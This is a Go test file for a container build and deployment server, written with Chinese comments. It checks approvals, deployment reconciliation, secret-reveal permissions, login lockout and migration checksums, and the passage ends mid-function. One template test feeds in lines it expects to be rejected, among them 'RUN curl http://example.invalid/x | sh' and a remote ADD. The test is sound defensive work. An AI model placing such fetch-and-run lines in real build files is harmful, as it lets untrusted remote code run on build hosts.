package server

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/sha256"
	"database/sql"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"

	"swr.local/swr-builder/internal/config"
	"swr.local/swr-builder/internal/contracts"
	"swr.local/swr-builder/internal/delivery"
	"swr.local/swr-builder/internal/migration"
	"swr.local/swr-builder/internal/security"
	"swr.local/swr-builder/internal/store"
)

// REL-01：命名空间级审批员的审批必须计入法定人数，发布进入排队。
func TestNamespaceApproverReachesQuorum(t *testing.T) {
	s, svc, job, admin, _ := deploymentFixture(t, false)
	ctx := context.Background()
	reviewer := workspaceUser(t, s, admin, "ns-approver", false)
	user, err := s.DB.One(ctx, "SELECT id FROM users WHERE username='ns-approver'")
	if err != nil {
		t.Fatal(err)
	}
	service, err := s.service(ctx, svc)
	if err != nil {
		t.Fatal(err)
	}
	code, body, _ := call(t, s, "POST", "/api/bindings", store.Row{"subject_id": user["id"], "role": "namespace_approver", "scope_type": "namespace", "scope_id": service["namespace_id"]}, admin, true)
	if code != 200 {
		t.Fatal(code, body)
	}
	if _, err = s.DB.Exec(ctx, "UPDATE namespaces SET tier='test',policy_json=$1 WHERE id=$2", `{"require_approval":true,"min_approvals":1}`, service["namespace_id"]); err != nil {
		t.Fatal(err)
	}
	code, item := submitTest(t, s, svc, job, admin)
	if code != 200 || item["status"] != "pending_approval" {
		t.Fatal(code, item)
	}
	path := "/api/deployments/" + store.String(item["id"])
	if code, body, _ = call(t, s, "POST", path+"/approve", store.Row{"comment": "已核对"}, reviewer, true); code != 200 {
		t.Fatal(code, body)
	}
	row, err := s.DB.One(ctx, "SELECT status FROM deployments WHERE id=$1", item["id"])
	if err != nil || row["status"] != "queued" {
		t.Fatal("namespace approver must satisfy the quorum", row, err)
	}
	d, err := s.DB.One(ctx, "SELECT * FROM deployments WHERE id=$1", item["id"])
	if err != nil {
		t.Fatal(err)
	}
	if ok, err := s.validApprovals(ctx, d, store.Row{"tier": "test"}); ok || err == nil {
		t.Fatal("approval review without namespace id must fail closed", ok, err)
	}
}

// REL-02：待核对发布可由发起人在人工核对后标记为失败，服务随即解除锁定。
func TestResolveUnknownDeploymentUnlocksService(t *testing.T) {
	s, svc, job, admin, _ := deploymentFixture(t, false)
	ctx := context.Background()
	code, submitted := submitTest(t, s, svc, job, admin)
	if code != 200 {
		t.Fatal(code, submitted)
	}
	id := store.Int(submitted["id"])
	if _, err := s.DB.Exec(ctx, "UPDATE deployments SET status='unknown',release_phase='applying',error='发布租约过期，请核对集群实际状态',lease_owner=NULL,lease_until=NULL WHERE id=$1", id); err != nil {
		t.Fatal(err)
	}
	path := "/api/deployments/" + store.String(id)
	code, detail, _ := call(t, s, "GET", path, nil, admin, false)
	if code != 200 || !store.Bool(detail["can_resolve"]) || !store.Bool(detail["can_resume"]) {
		t.Fatal(code, detail)
	}
	if code, body, _ := call(t, s, "POST", path+"/resolve", store.Row{"comment": "  "}, admin, true); code != 400 {
		t.Fatal("resolution requires a written conclusion", code, body)
	}
	outsider := workspaceUser(t, s, admin, "resolve-outsider", false)
	if code, body, _ := call(t, s, "POST", path+"/resolve", store.Row{"comment": "无权限"}, outsider, true); code != 403 {
		t.Fatal(code, body)
	}
	// 仍持有执行租约（例如另一个实例正在恢复）时不能核对。
	if _, err := s.DB.Exec(ctx, "UPDATE deployments SET lease_owner='other-worker' WHERE id=$1", id); err != nil {
		t.Fatal(err)
	}
	if code, body, _ := call(t, s, "POST", path+"/resolve", store.Row{"comment": "集群中 Deployment 仍为旧版本"}, admin, true); code != 409 {
		t.Fatal("leased deployment must not be resolved", code, body)
	}
	if _, err := s.DB.Exec(ctx, "UPDATE deployments SET lease_owner=NULL WHERE id=$1", id); err != nil {
		t.Fatal(err)
	}
	if code, body, _ := call(t, s, "POST", path+"/resolve", store.Row{"comment": "集群中 Deployment 仍为旧版本"}, admin, true); code != 200 || body["status"] != "failed" {
		t.Fatal(code, body)
	}
	row, err := s.DB.One(ctx, "SELECT status,release_phase,error,finished_at FROM deployments WHERE id=$1", id)
	if err != nil || row["status"] != "failed" || row["release_phase"] != "reconciled" || row["error"] != "人工核对：集群中 Deployment 仍为旧版本" || row["finished_at"] == nil {
		t.Fatal(row, err)
	}
	if code, body, _ := call(t, s, "POST", path+"/resolve", store.Row{"comment": "重复"}, admin, true); code != 409 {
		t.Fatal(code, body)
	}
	audits, err := s.DB.One(ctx, "SELECT COUNT(*) AS n FROM audit_logs WHERE action='deployment.resolve' AND target=$1", store.String(id))
	if err != nil || store.Int(audits["n"]) != 1 {
		t.Fatal(audits, err)
	}
	plan := snapshotTestPlan(t, s, svc, job, admin)
	if code, again := submitPlanTest(s, svc, job, admin, plan["preview_token"], "test-operation-after-resolve"); code != 200 || store.Int(again["id"]) == id {
		t.Fatal("service must accept a new release after resolution", code, again)
	}
}

// BLD-01：待核对构建只有在仓库镜像确属本任务（任务标记、平台私有标记、平台与已记录摘要都一致）时才确认为成功。
func TestReconcileBuildRejectsForeignOrMismatchedImages(t *testing.T) {
	s := testServer(t)
	cookie := loginTest(t, s)
	ctx := context.Background()
	type image struct {
		labels store.Row
		arch   string
	}
	var mu sync.Mutex
	images := map[string]image{}
	digest := "sha256:" + strings.Repeat("b", 64)
	reg := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()
		if tag, ok := strings.CutPrefix(r.URL.Path, "/v2/team/demo/manifests/"); ok {
			if _, found := images[tag]; !found {
				w.WriteHeader(http.StatusNotFound)
				return
			}
			w.Header().Set("Docker-Content-Digest", digest)
			write(w, 200, store.Row{"schemaVersion": 2, "config": store.Row{"digest": "cfg-" + tag}, "layers": []any{}})
			return
		}
		if tag, ok := strings.CutPrefix(r.URL.Path, "/v2/team/demo/blobs/cfg-"); ok {
			img := images[tag]
			write(w, 200, store.Row{"architecture": img.arch, "os": "linux", "config": store.Row{"Labels": img.labels}})
			return
		}
		w.WriteHeader(http.StatusNotFound)
	}))
	defer reg.Close()
	status, proj, _ := call(t, s, "POST", "/api/projects", store.Row{"name": "核对来源项目", "slug": "reconcile-origin"}, cookie, true)
	if status != 200 {
		t.Fatal(status, proj)
	}
	status, app, _ := call(t, s, "POST", "/api/apps", store.Row{"project_id": proj["id"], "name": "demo", "repository": "demo"}, cookie, true)
	if status != 200 {
		t.Fatal(status, app)
	}
	status, conn, _ := call(t, s, "POST", "/api/registries", store.Row{"name": "核对来源仓库", "server": reg.URL, "insecure": true, "tiers": []string{"dev", "test", "prod"}}, cookie, true)
	if status != 200 {
		t.Fatal(status, conn)
	}
	cases := []struct {
		tag, platform, recorded, want, reason string
		marked, ownLabel, ownMarker           bool
		arch                                  string
	}{
		{tag: "2.0.1", platform: "linux/amd64", arch: "amd64", marked: true, ownLabel: false, ownMarker: false, want: "failed", reason: "外部推送"},
		{tag: "2.0.2", platform: "linux/arm64", arch: "amd64", marked: true, ownLabel: true, ownMarker: true, want: "failed", reason: "平台"},
		{tag: "2.0.3", platform: "linux/amd64", arch: "amd64", marked: true, ownLabel: true, ownMarker: true, recorded: "sha256:" + strings.Repeat("c", 64), want: "failed", reason: "摘要"},
		{tag: "2.0.4", platform: "linux/amd64", arch: "amd64", marked: true, ownLabel: true, ownMarker: false, want: "failed", reason: "构建标记"},
		{tag: "2.0.5", platform: "linux/amd64", arch: "amd64", marked: true, ownLabel: true, ownMarker: true, want: "success"},
		// 升级前入队的任务没有私有标记，仅核对任务标记与平台。
		{tag: "2.0.6", platform: "", arch: "amd64", marked: false, ownLabel: true, ownMarker: false, want: "success"},
	}
	for _, tc := range cases {
		snapshot := store.Row{"platform": tc.platform}
		if tc.marked {
			snapshot["build_marker"] = true
		}
		imageRef := strings.TrimPrefix(reg.URL, "http://") + "/team/demo:" + tc.tag
		row := store.Row{"project_id": proj["id"], "app_id": app["id"], "registry_id": conn["id"], "registry_version": conn["version"], "repository": "team/demo", "new_tag": tc.tag, "image": imageRef, "mode": "full", "status": "unknown", "step": "push", "app_snapshot": store.JSON(snapshot), "created_by": 1, "created_at": now()}
		if tc.recorded != "" {
			row["digest"] = tc.recorded
		}
		id, err := store.Insert(ctx, s.DB.SQL, "jobs", row)
		if err != nil {
			t.Fatal(err)
		}
		labels := store.Row{"swr-builder.job": "999999"}
		if tc.ownLabel {
			labels["swr-builder.job"] = strconv.FormatInt(id, 10)
		}
		if tc.ownMarker {
			labels["swr-builder.job-marker"] = s.buildJobMarker(store.Row{"id": id, "image": imageRef, "new_tag": tc.tag})
		}
		mu.Lock()
		images[tc.tag] = image{labels: labels, arch: tc.arch}
		mu.Unlock()
		status, res, _ := call(t, s, "POST", "/api/jobs/"+strconv.FormatInt(id, 10)+"/reconcile", nil, cookie, true)
		if status != 200 || res["status"] != tc.want || !strings.Contains(store.String(res["reason"]), tc.reason) {
			t.Fatal(tc.tag, status, res)
		}
		job, err := s.DB.One(ctx, "SELECT status,error,digest FROM jobs WHERE id=$1", id)
		if err != nil || job["status"] != tc.want {
			t.Fatal(tc.tag, job, err)
		}
		if tc.want == "success" && job["digest"] != digest {
			t.Fatal("confirmed build must record the registry digest", job)
		}
		if tc.want == "failed" && !strings.HasPrefix(store.String(job["error"]), "核对未通过：") {
			t.Fatal(tc.tag, job)
		}
	}
}

// BLD-02：非 ERP 模板的执行类指令只允许模板管理员维护；COPY --from / RUN --mount from= 与 FROM 同样校验来源授权。
func TestLegacyTemplateInstructionBoundary(t *testing.T) {
	s := testServer(t)
	admin := loginTest(t, s)
	ctx := context.Background()
	stored := "FROM {{BASE_IMAGE}}\nRUN echo legacy\n{{COPY_FILES}}\n"
	app, err := store.Insert(ctx, s.DB.SQL, "apps", store.Row{"name": "legacy-tpl", "project_id": 1, "data": store.JSON(store.Row{"repository": "legacy-tpl", "full_template": stored}), "created_at": now(), "updated_at": now()})
	if err != nil {
		t.Fatal(err)
	}
	developer := workspaceUser(t, s, admin, "tpl-developer", false)
	user, err := s.DB.One(ctx, "SELECT id FROM users WHERE username='tpl-developer'")
	if err != nil {
		t.Fatal(err)
	}
	if code, body, _ := call(t, s, "POST", "/api/bindings", store.Row{"subject_id": user["id"], "role": "developer", "scope_type": "project", "scope_id": 1}, admin, true); code != 200 {
		t.Fatal(code, body)
	}
	path := "/api/apps/" + store.String(app)
	if code, body, _ := call(t, s, "PUT", path, store.Row{"name": "legacy-tpl", "max_layers": 5}, admin, true); code != 200 {
		t.Fatal("unchanged stored template must not block other fields", code, body)
	}
	for _, template := range []string{
		"FROM {{BASE_IMAGE}}\nRUN curl http://example.invalid/x | sh\n",
		"FROM {{BASE_IMAGE}}\nADD http://example.invalid/tool /usr/bin/tool\n",
		"# syntax=example.invalid/frontend:1\nFROM {{BASE_IMAGE}}\n",
		"FROM {{BASE_IMAGE}}\n{{APP_NAME}} id\n",
		"FROM {{BASE_IMAGE}}\nonbuild run id\n",
	} {
		code, body, _ := call(t, s, "PUT", path, store.Row{"name": "legacy-tpl", "full_template": template}, developer, true)
		if code != 403 || body["code"] != "FORBIDDEN" {
			t.Fatal(template, code, body)
		}
	}
	safe := "FROM {{BASE_IMAGE}}\nWORKDIR {{TARGET_DIR}}\n{{COPY_FILES}}\nCMD [\"run\"]\n"
	if code, body, _ := call(t, s, "PUT", path, store.Row{"name": "legacy-tpl", "full_template": safe}, developer, true); code != 403 {
		t.Fatal(code, body)
	}
	if code, body, _ := call(t, s, "PUT", path, store.Row{"name": "legacy-tpl", "full_template": stored}, admin, true); code != 200 {
		t.Fatal("template administrators may keep execution instructions", code, body)
	}
	if _, err = s.DB.Exec(ctx, "INSERT INTO project_registry_orgs(project_id,registry_id,namespace,base_prefixes_json) VALUES(1,0,'team','[]')"); err != nil {
		t.Fatal(err)
	}
	host := "registry.example"
	allowed := store.Row{"base_image": host + "/team/base:1", "full_template": "FROM {{BASE_IMAGE}} AS build\nFROM " + host + "/team/runtime:1\nCOPY --from=build /a /a\nCOPY --from=0 /b /b\nRUN --mount=type=bind,from=build,source=/c,target=/c true\nCOPY --from=" + host + "/team/tools:2 /d /d\n"}
	if err := validateLegacySources(ctx, s.DB.SQL, 1, 0, host, allowed); err != nil {
		t.Fatal("stage names, stage indexes and authorized images must pass", err)
	}
	for _, line := range []string{"COPY --from=" + host + "/other/tools:1 /x /x", "RUN --mount=type=bind,from=" + host + "/other/tools:1,target=/x true", "COPY --from=docker.io/library/busybox /bin/sh /sh"} {
		denied := store.Row{"base_image": host + "/team/base:1", "full_template": "FROM {{BASE_IMAGE}}\n" + line + "\n"}
		var problem *APIError
		if err := validateLegacySources(ctx, s.DB.SQL, 1, 0, host, denied); !errors.As(err, &problem) || problem.Code != "REGISTRY_SOURCE_DENIED" {
			t.Fatal(line, err)
		}
	}
}

// CFG-01：命名空间级 secret.view 只能查看本单元实际使用的敏感值，不能借单元读取环境中其他应用专用的口令。
func TestNamespaceSecretsRequirePlatformAdministrator(t *testing.T) {
	s := testServer(t)
	admin := loginTest(t, s)
	ctx := context.Background()
	hit := func(c *http.Cookie, method, path string, body any, want int) store.Row {
		t.Helper()
		code, res, _ := call(t, s, method, path, body, c, method != "GET")
		if code != want {
			t.Fatal(method, path, code, res)
		}
		return res
	}
	env := hit(admin, "POST", "/api/environments", store.Row{"name": "敏感边界环境", "code": "secret-scope", "tier": "test"}, 200)
	eid := store.String(env["id"])
	proj := hit(admin, "POST", "/api/projects", store.Row{"name": "敏感边界项目", "slug": "secret-scope"}, 200)
	app := hit(admin, "POST", "/api/apps", store.Row{"project_id": proj["id"], "name": "scope-api", "repository": "scope-api"}, 200)
	kubeYAML := "apiVersion: v1\nkind: Config\ncurrent-context: ctx\nclusters:\n- name: c\n  cluster:\n    server: https://10.0.0.1:6443\n    insecure-skip-tls-verify: true\nusers:\n- name: u\n  user:\n    token: fixture-token\ncontexts:\n- name: ctx\n  context:\n    cluster: c\n    user: u\n"
	cluster := hit(admin, "POST", "/api/clusters", store.Row{"name": "secret-scope-cluster", "kubeconfig": kubeYAML, "tiers": []string{"test"}}, 200)
	ns := hit(admin, "POST", "/api/namespaces", store.Row{"cluster_id": cluster["id"], "environment_id": env["id"], "name": "secret-scope-ns", "tier": "test"}, 200)
	hit(admin, "POST", "/api/projects/"+store.String(proj["id"])+"/namespaces", store.Row{"namespace_id": ns["id"]}, 200)
	hit(admin, "PUT", "/api/namespaces/"+store.String(ns["id"])+"/profile", store.Row{"profile": store.Row{"defaults": store.Row{"replicas": 1}}}, 200)
	sid := createEnvironmentUnit(t, s, admin, eid, store.Row{"project_id": proj["id"], "app_id": app["id"], "namespace_id": ns["id"], "name": "scope-svc"}, store.Row{"mode": "managed", "replicas": 1})
	used := hit(admin, "POST", "/api/environments/"+eid+"/system-config", store.Row{"key": "USED_TOKEN", "kind": "secret_env", "value": "used-secret", "enabled": true}, 200)
	other := hit(admin, "POST", "/api/environments/"+eid+"/system-config", store.Row{"key": "OTHER_TOKEN", "kind": "secret_env", "value": "other-secret", "enabled": true}, 200)
	page := hit(admin, "GET", "/api/environments/"+eid+"/system-config?view=sensitive&unit_id="+strconv.FormatInt(sid, 10)+"&key=USED_TOKEN", nil, 200)
	base := store.Object(store.Array(page["items"])[0])["base_version"]
	hit(admin, "PUT", "/api/environments/"+eid+"/system-config/"+store.String(used["id"]), store.Row{"unit_id": sid, "base_version": base, "referenced": true}, 200)
	viewer := workspaceUser(t, s, admin, "ns-secret-viewer", false)
	user, err := s.DB.One(ctx, "SELECT id FROM users WHERE username='ns-secret-viewer'")
	if err != nil {
		t.Fatal(err)
	}
	hit(admin, "POST", "/api/bindings", store.Row{"subject_id": user["id"], "role": "namespace_owner", "scope_type": "namespace", "scope_id": ns["id"]}, 200)
	reveal := func(field any) string {
		return "/api/environments/" + eid + "/system-config/" + store.String(field) + "/reveal"
	}
	hit(viewer, "POST", reveal(used["id"]), store.Row{"unit_id": sid}, 403)
	if got := hit(admin, "POST", reveal(used["id"]), store.Row{"unit_id": sid}, 200); got["value"] != "used-secret" {
		t.Fatal(got)
	}
	hit(viewer, "POST", reveal(other["id"]), store.Row{"unit_id": sid}, 403)
	hit(viewer, "POST", reveal(other["id"]), store.Row{}, 403)
	if got := hit(admin, "POST", reveal(other["id"]), store.Row{"unit_id": sid}, 200); got["value"] != "other-secret" {
		t.Fatal("global secret.view keeps full access", got)
	}
}

// CFG-02：敏感值内嵌的 ${...} 必须在预览阶段补齐或报缺，物化时才能展开。
func TestArtifactNestedSecretReferencesResolvedAtPreview(t *testing.T) {
	s, sid, _, cookie, _ := deploymentFixture(t, false)
	ctx := context.Background()
	svc, err := s.service(ctx, sid)
	if err != nil {
		t.Fatal(err)
	}
	var b, body bytes.Buffer
	z := zip.NewWriter(&b)
	for _, f := range [][2]string{{"global", "plain=1\n"}, {"secret", "dsn=${DSN}\nspring_start_class=Fixture\n"}} {
		w, e := z.Create("config_" + f[0] + "/v1/application-" + f[0] + ".properties")
		if e != nil {
			t.Fatal(e)
		}
		io.WriteString(w, f[1])
	}
	z.Close()
	mw := multipart.NewWriter(&body)
	part, _ := mw.CreateFormFile("file", "deployment.zip")
	part.Write(b.Bytes())
	mw.Close()
	r := httptest.NewRequest("POST", fmt.Sprintf("/api/apps/%d/config-artifacts", store.Int(svc["app_id"])), &body)
	r.AddCookie(cookie)
	r.Header.Set("X-Requested-With", "XMLHttpRequest")
	r.Header.Set("Content-Type", mw.FormDataContentType())
	w := httptest.NewRecorder()
	s.ServeHTTP(w, r)
	if w.Code != 200 {
		t.Fatal(w.Code, w.Body.String())
	}
	var version store.Row
	json.Unmarshal(w.Body.Bytes(), &version)
	hit := func(method, url string, m store.Row) store.Row {
		t.Helper()
		code, res, _ := call(t, s, method, url, m, cookie, true)
		if code != 200 {
			t.Fatal(method, url, code, res)
		}
		return res
	}
	ac := fmt.Sprintf("/api/services/%d/config-artifact", sid)
	current := hit("GET", ac, nil)
	hit("PUT", ac, store.Row{"config_artifact_version_id": version["id"], "base_version": current["base_version"]})
	putSecret := func(key, value string) {
		hit("POST", "/api/config-sets", store.Row{"scope_type": "service", "scope_id": sid, "name": "secret-" + strings.ReplaceAll(strings.ToLower(key), "_", "-"), "level": "service", "kind": "secret_env", "entries": []any{store.Row{"key": key, "value": value}}})
	}
	putSecret("DSN", "postgres://app:${DB_PASS}@db.example:5432/orders")
	image := "repo.test/org/fixture@sha256:" + strings.Repeat("a", 64)
	svc, _ = s.service(ctx, sid)
	_, inputs, err := s.render(ctx, svc, image, 0)
	if err == nil || !strings.Contains(err.Error(), "DB_PASS") || !strings.Contains(store.JSON(inputs["missing_fields"]), "DB_PASS") {
		t.Fatal("nested secret reference must be reported at preview", err, inputs)
	}
	putSecret("DB_PASS", "nested-private-pass")
	svc, _ = s.service(ctx, sid)
	objects, _, err := s.render(ctx, svc, image, 0)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(store.JSON(redactObjects(objects)), "nested-private-pass") {
		t.Fatal("preview must not expose decrypted values")
	}
	var secret store.Row
	for _, o := range objects {
		if objectKey(o) == "Secret/orders-secret-properties" {
			secret = o
		}
	}
	sealed, err := s.sealArtifactObjects([]store.Row{secret})
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(store.JSON(sealed), "nested-private-pass") {
		t.Fatal("sealed recipe leaked a decrypted value")
	}
	m, err := s.materialize(ctx, sealed[0])
	if err != nil {
		t.Fatal("materialization must find the nested input", err)
	}
	text, _ := base64.StdEncoding.DecodeString(store.String(store.Object(m["data"])["application-secret.properties"]))
	if !strings.Contains(string(text), "dsn=postgres://app:nested-private-pass@db.example:5432/orders") {
		t.Fatal("nested secret was not expanded")
	}
}

// SEC-01：待核对的发布会阻止回收服务；服务已回收时不能再恢复执行，只能核对为失败。
func TestRecycleBlockedByUnknownDeployment(t *testing.T) {
	s, svc, job, admin, _ := deploymentFixture(t, false)
	ctx := context.Background()
	code, submitted := submitTest(t, s, svc, job, admin)
	if code != 200 {
		t.Fatal(code, submitted)
	}
	id := store.Int(submitted["id"])
	if _, err := s.DB.Exec(ctx, "UPDATE deployments SET status='unknown',lease_owner=NULL WHERE id=$1", id); err != nil {
		t.Fatal(err)
	}
	input := contracts.RecycleRequest{Target: contracts.RecycleTarget{Type: "service", ID: svc}}
	preview := recycleOK(t, s, admin, "POST", "/api/recycle/preview", 200, input, "")
	if store.Bool(preview["can_apply"]) || !strings.Contains(store.JSON(preview["blockers"]), "待核对的发布") {
		t.Fatal("unknown deployment must block recycling", preview)
	}
	// 旧数据中可能已存在“服务已回收、发布待核对”的记录：恢复执行被拒绝，核对出口仍然可用。
	if _, err := s.DB.Exec(ctx, "UPDATE services SET deleted_at=CURRENT_TIMESTAMP WHERE id=$1", svc); err != nil {
		t.Fatal(err)
	}
	path := "/api/deployments/" + store.String(id)
	if code, body, _ := call(t, s, "POST", path+"/resume", store.Row{}, admin, true); code != 409 {
		t.Fatal(code, body)
	}
	if code, body, _ := call(t, s, "POST", path+"/resolve", store.Row{"comment": "服务已下线，集群对象已人工清理"}, admin, true); code != 200 {
		t.Fatal(code, body)
	}
}

// SEC-02：恢复旧墓碑账号（batch_id=0）时账号保持停用，旧会话与 API 令牌全部失效。
func TestRestoreLegacyUserTombstoneStaysDisabled(t *testing.T) {
	s := testServer(t)
	admin := loginTest(t, s)
	ctx := context.Background()
	session := workspaceUser(t, s, admin, "legacy-tomb", false)
	user, err := s.DB.One(ctx, "SELECT id FROM users WHERE username='legacy-tomb'")
	if err != nil {
		t.Fatal(err)
	}
	if _, err = s.DB.Exec(ctx, "INSERT INTO api_tokens(user_id,name,token_hash,prefix,created_at) VALUES($1,'legacy','legacy-token-hash','swr_',CURRENT_TIMESTAMP)", user["id"]); err != nil {
		t.Fatal(err)
	}
	// 模拟 v2 导入或早期软删除：只写了 deleted_at，账号仍为启用状态，会话与令牌都还在。
	if _, err = s.DB.Exec(ctx, "UPDATE users SET deleted_at=CURRENT_TIMESTAMP WHERE id=$1", user["id"]); err != nil {
		t.Fatal(err)
	}
	restore := contracts.RestoreRequest{Items: []contracts.RecycleTarget{{Type: "user", ID: store.Int(user["id"])}}}
	preview := recycleOK(t, s, admin, "POST", "/api/recycle/restore/preview", 200, restore, "")
	if !store.Bool(preview["can_apply"]) {
		t.Fatal(preview)
	}
	restore.PreviewToken = store.String(preview["token"])
	recycleOK(t, s, admin, "POST", "/api/recycle/restore", 200, restore, "legacy-user-restore")
	row, err := s.DB.One(ctx, "SELECT enabled,(SELECT COUNT(*) FROM sessions WHERE user_id=$1) AS sessions,(SELECT COUNT(*) FROM api_tokens WHERE user_id=$1) AS tokens FROM users WHERE id=$1 AND deleted_at IS NULL", user["id"])
	if err != nil || store.Bool(row["enabled"]) || store.Int(row["sessions"]) != 0 || store.Int(row["tokens"]) != 0 {
		t.Fatal(row, err)
	}
	if code, body, _ := call(t, s, "GET", "/api/auth/me", nil, session, false); code != 401 {
		t.Fatal("old session must not survive restore", code, body)
	}
	if code, body, _ := call(t, s, "POST", "/api/auth/login", store.Row{"username": "legacy-tomb", "password": "ReviewTest1234"}, nil, true); code == 200 {
		t.Fatal("restored account must stay disabled", code, body)
	}
}

// SEC-03：并发的错误口令请求同样受失败阈值约束，最多校验 MaxLoginFailures 次。
func TestConcurrentLoginFailuresRespectThreshold(t *testing.T) {
	s := testServer(t)
	admin := loginTest(t, s)
	workspaceUser(t, s, admin, "burst-target", false)
	var wg sync.WaitGroup
	var mu sync.Mutex
	codes := map[int]int{}
	for i := 0; i < 20; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			r := httptest.NewRequest("POST", "/api/auth/login", strings.NewReader(store.JSON(store.Row{"username": "burst-target", "password": "WrongPassword123"})))
			r.Header.Set("Content-Type", "application/json")
			r.Header.Set("X-Requested-With", "XMLHttpRequest")
			r.RemoteAddr = "192.0.2.10:40000"
			w := httptest.NewRecorder()
			s.ServeHTTP(w, r)
			mu.Lock()
			codes[w.Code]++
			mu.Unlock()
		}()
	}
	wg.Wait()
	if codes[401] > s.Config.Security.MaxLoginFailures || codes[401]+codes[429] != 20 {
		t.Fatal("concurrent attempts bypassed the failure threshold", codes)
	}
	r := httptest.NewRequest("POST", "/api/auth/login", strings.NewReader(store.JSON(store.Row{"username": "burst-target", "password": "ReviewTest1234"})))
	r.Header.Set("Content-Type", "application/json")
	r.Header.Set("X-Requested-With", "XMLHttpRequest")
	r.RemoteAddr = "192.0.2.10:40001"
	w := httptest.NewRecorder()
	s.ServeHTTP(w, r)
	if w.Code != 429 {
		t.Fatal("account must stay locked inside the window", w.Code, w.Body.String())
	}
}

// OPS-02：v2 源库的表不在 public（openGauss 业务用户的同名 schema）时也必须完整导入；缺表时拒绝导入。
func TestV2ImportReadsSourceCurrentSchema(t *testing.T) {
	ctx := context.Background()
	holder := isolatedTestDB(t)
	if _, err := holder.Exec(ctx, "CREATE SCHEMA legacy"); err != nil {
		t.Fatal(err)
	}
	row, err := holder.One(ctx, "SELECT current_database() AS name")
	if err != nil {
		t.Fatal(err)
	}
	name := store.String(row["name"])
	driver := os.Getenv("SWR_TEST_DATABASE_DRIVER")
	dsn, err := url.Parse(os.Getenv("SWR_TEST_DATABASE_URL"))
	if err != nil {
		t.Fatal(err)
	}
	dsn.Path = "/" + name
	query := dsn.Query()
	query.Set("search_path", "legacy")
	dsn.RawQuery = query.Encode()
	source, err := store.Open(ctx, dsn.String(), driver, 2)
	if err != nil {
		t.Fatal(err)
	}
	defer source.SQL.Close()
	if err = source.Tx(ctx, func(tx *sql.Tx) error { return store.MigrateSchema(ctx, tx, 9) }); err != nil {
		t.Fatal(err)
	}
	if _, err = store.Insert(ctx, source.SQL, "users", store.Row{"username": "schema-admin", "password_hash": security.HashPassword("TestAdmin1234"), "role": "admin", "created_at": now(), "updated_at": now()}); err != nil {
		t.Fatal(err)
	}
	if public, err := holder.One(ctx, "SELECT COUNT(*) AS n FROM information_schema.tables WHERE table_schema='public' AND table_name='users'"); err != nil || store.Int(public["n"]) != 0 {
		t.Fatal("fixture must keep v2 tables out of public", public, err)
	}
	importInto := func(suffix string) (store.Row, *store.DB, error) {
		t.Helper()
		var from, to config.Config
		from.Database.URL, from.Database.Driver, from.DataDir = dsn.String(), driver, t.TempDir()
		if err := os.WriteFile(filepath.Join(from.DataDir, "secret.key"), []byte(base64.RawURLEncoding.EncodeToString(make([]byte, 32))), 0600); err != nil {
			t.Fatal(err)
		}
		targetName := name + suffix
		create := "CREATE DATABASE " + targetName
		if driver == "opengauss" {
			create += " ENCODING 'UTF8' LC_COLLATE 'C' LC_CTYPE 'C' TEMPLATE template0 DBCOMPATIBILITY 'PG'"
		}
		if _, err := holder.Exec(ctx, create); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { holder.Exec(ctx, "DROP DATABASE "+targetName) })
		target, _ := url.Parse(os.Getenv("SWR_TEST_DATABASE_URL"))
		target.Path = "/" + targetName
		to.Database.URL, to.Database.Driver, to.DataDir = target.String(), driver, filepath.Join(t.TempDir(), "imported")
		report, err := migration.ImportV2(ctx, from, to, false)
		if err != nil {
			return report, nil, err
		}
		db, err := store.Open(ctx, to.Database.URL, driver, 2)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { db.SQL.Close() })
		return report, db, nil
	}
	_, imported, err := importInto("_schema")
	if err != nil {
		t.Fatal(err)
	}
	if user, err := imported.One(ctx, "SELECT COUNT(*) AS n FROM users WHERE username='schema-admin'"); err != nil || store.Int(user["n"]) != 1 {
		t.Fatal("accounts in the source schema were silently skipped", user, err)
	}
	if _, err = source.Exec(ctx, "DROP TABLE patch_scripts"); err != nil {
		t.Fatal(err)
	}
	if _, _, err = importInto("_missing"); err == nil || !strings.Contains(err.Error(), "patch_scripts") {
		t.Fatal("a missing v2 table must stop the import", err)
	}
}

// OPS-01：已执行迁移的内容哈希首次按当前定义登记，之后与内置定义严格比对。
func TestMigrationContentChecksumBackfillAndVerify(t *testing.T) {
	ctx := context.Background()
	db := isolatedTestDB(t)
	if err := db.Migrate(ctx); err != nil {
		t.Fatal(err)
	}
	rows, err := db.Query(ctx, "SELECT version,content_checksum FROM schema_migrations ORDER BY version")
	if err != nil || len(rows) != store.SchemaVersion {
		t.Fatal(rows, err)
	}
	migrations, err := store.Migrations()
	if err != nil {
		t.Fatal(err)
	}
	for i, m := range migrations {
		if rows[i]["content_checksum"] != store.ContentChecksum(m) {
			t.Fatal("fresh installs must record content checksums", m.Version, rows[i])
		}
	}
	// 升级前的库没有内容哈希：首次运行回填，不报错。
	if _, err = db.Exec(ctx, "UPDATE schema_migrations SET content_checksum=NULL"); err != nil {
		t.Fatal(err)
	}
	if err = db.Migrate(ctx); err != nil {
		t.Fatal(err)
	}
	if row, err := db.One(ctx, "SELECT COUNT(*) AS n FROM schema_migrations WHERE content_checksum IS NULL"); err != nil || store.Int(row["n"]) != 0 {
		t.Fatal("legacy rows must be backfilled", row, err)
	}
	// 记录与内置定义不一致，说明已发布迁移被改过：拒绝启动。
	if _, err = db.Exec(ctx, "UPDATE schema_migrations SET content_checksum='tampered' WHERE version=$1", store.SchemaVersion); err != nil {
		t.Fatal(err)
	}
	if err = db.Migrate(ctx); err == nil || !strings.Contains(err.Error(), "不得修改") {
		t.Fatal("modified released migration must be detected", err)
	}
}

// 2026-12-03：已发布迁移去除已停用的产品名称后，执行过旧文本的库按旧哈希识别并改登记，第 48 版转换数据中的标签与取值。
func TestRewrittenMigrationsUpgradeEarlierDatabases(t *testing.T) {
	ctx := context.Background()
	s := testServer(t)
	db := s.DB
	rewritten := store.RewrittenMigrations()
	if len(rewritten) == 0 {
